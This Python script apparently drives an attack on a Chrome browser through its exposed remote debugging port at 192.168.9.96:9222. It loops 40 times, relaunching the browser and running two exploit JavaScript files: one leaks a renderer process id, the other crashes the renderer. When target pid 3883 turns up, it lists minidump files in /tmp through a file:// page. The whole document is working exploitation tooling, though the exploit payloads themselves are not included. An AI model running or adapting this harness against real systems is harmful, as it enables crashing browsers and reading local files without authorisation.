import subprocess, re, time, json
targets={3883}
def run(cmd, timeout=15):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json")
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1')
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return
def evalpid():
    out=run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"')
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def crash():
    run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1')
    time.sleep(1)
def list_tmp():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///tmp/'")
    try:
        d=json.loads(out)
        return re.findall(r'addRow\("([^"]+)"', d['html'])
    except Exception:
        return []
if not cdp_alive(): launch()
for i in range(40):
    if not cdp_alive(): launch()
    pid=evalpid()
    if pid is None:
        launch(); pid=evalpid()
    print('cycle',i,'inner',pid, flush=True)
    if pid in targets:
        print('HIT',pid, flush=True)
        crash()
        time.sleep(1)
        if not cdp_alive(): launch()
        names=list_tmp()
        print('minidumps:', [n for n in names if n.startswith('minidump-')], flush=True)
        break
    crash()
